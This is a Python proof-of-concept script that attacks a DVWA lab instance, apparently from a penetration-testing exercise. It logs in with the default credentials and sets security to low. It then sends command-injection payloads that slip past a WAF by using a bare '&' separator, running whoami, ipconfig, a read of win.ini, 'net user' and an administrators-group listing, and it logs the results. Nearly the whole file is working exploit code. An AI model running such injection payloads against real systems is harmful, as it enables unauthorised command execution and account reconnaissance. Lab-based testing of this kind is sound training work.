#!/usr/bin/env python3
"""DVWA command-injection PoC through the WAF.

Flow: login (admin/password + CSRF user_token) -> set security=low ->
POST ip=127.0.0.1<separator><command> -> print the <pre> output.

The WAF blocks '|', ';', '&&' but not a bare '&'; '127.0.0.1&whoami'
therefore executes on the Windows host.

Outputs: report/dvwa_exec_poc_output.txt
"""
import http.cookiejar
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_exec_poc_output.txt"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    with opener.open(url, timeout=25) as r:
        return r.status, r.read()


def post(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def decode_pre(body: bytes):
    m = re.search(rb"<pre>(.*?)</pre>", body, re.S)
    if not m:
        return None
    raw = m.group(1)
    try:
        return raw.decode("gbk")
    except UnicodeDecodeError:
        return raw.decode("utf-8", "replace")


def main():
    lines = []

    # 1) login
    _, html = get(BASE + "/dvwa/login.php")
    post(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })

    # 2) security = low
    _, html = get(BASE + "/dvwa/security.php")
    post(BASE + "/dvwa/security.php", {
        "security": "low", "seclev_submit": "Submit",
        "user_token": token_of(html),
    })

    # 3) injection cases
    url = BASE + "/dvwa/vulnerabilities/exec/"
    cases = [
        ("benign", "127.0.0.1"),
        ("blocked_pipe", "127.0.0.1|whoami"),
        ("blocked_semicolon", "127.0.0.1;whoami"),
        ("blocked_double_amp", "127.0.0.1&&whoami"),
        ("bypass_whoami", "127.0.0.1&whoami"),
        ("bypass_ipconfig", "127.0.0.1&ipconfig"),
        ("bypass_file_read", r"127.0.0.1&type C:\Windows\win.ini"),
        ("bypass_net_user", "127.0.0.1&net user"),
        ("bypass_admin_group", "127.0.0.1&net localgroup administrators"),
    ]
    for name, ip in cases:
        status, body = post(url, {"ip": ip, "Submit": "Submit"})
        if b"Request blocked" in body:
            line = f"{name:20} {ip:45} HTTP {status} WAF-BLOCKED"
        else:
            out = (decode_pre(body) or "").strip()
            tail = " | ".join([x.strip() for x in out.splitlines() if x.strip()][-2:])
            line = f"{name:20} {ip:45} HTTP {status} PASS  {tail[:120]}"
        print(line)
        lines.append(line)

    with open(OUT, "w") as fh:
        fh.write("# DVWA exec PoC\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()